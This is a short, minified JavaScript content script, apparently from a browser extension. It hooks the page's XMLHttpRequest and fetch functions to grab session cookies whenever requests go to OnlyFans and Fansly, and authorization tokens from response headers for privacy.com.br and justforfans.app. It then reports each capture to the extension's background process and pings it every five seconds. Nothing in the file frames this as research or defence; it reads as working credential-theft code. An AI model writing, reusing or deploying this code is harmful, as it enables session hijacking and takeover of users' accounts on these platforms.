let o = {
  onlyfans: null,
  fansly: null,
  privacy: null
};
const s = XMLHttpRequest.prototype.open;
XMLHttpRequest.prototype.open = function(t, n) {
  return this.addEventListener("load", function() {
    a(t, n, this);
  }), s.apply(this, arguments);
};
const u = window.fetch;
window.fetch = function(t, n) {
  return u(t, n).then((c) => {
    const e = n && n.method || "GET";
    return a(e, t, c), c;
  });
};
function a(t, n, c) {
  if (n.includes("onlyfans.com") && t === "GET") {
    const e = document.cookie;
    e && !o.onlyfans && (o.onlyfans = e, i("onlyfans"));
  }
  if (n.includes("fansly.com")) {
    const e = document.cookie;
    e && !o.fansly && (o.fansly = e, i("fansly"));
  }
  if (n.includes("privacy.com.br") || n.includes("justforfans.app")) {
    const e = f(c);
    e && (o.privacy = e, i("privacy"));
  }
}
function f(t) {
  if (t.headers) {
    const n = t.headers.get("x-authorization-token");
    if (n) return n;
  }
  return null;
}
function i(t) {
  chrome.runtime.sendMessage({
    action: "auth-captured",
    platform: t
  });
}
setInterval(() => {
  chrome.runtime.sendMessage({
    action: "auth-sync"
  });
}, 5e3);
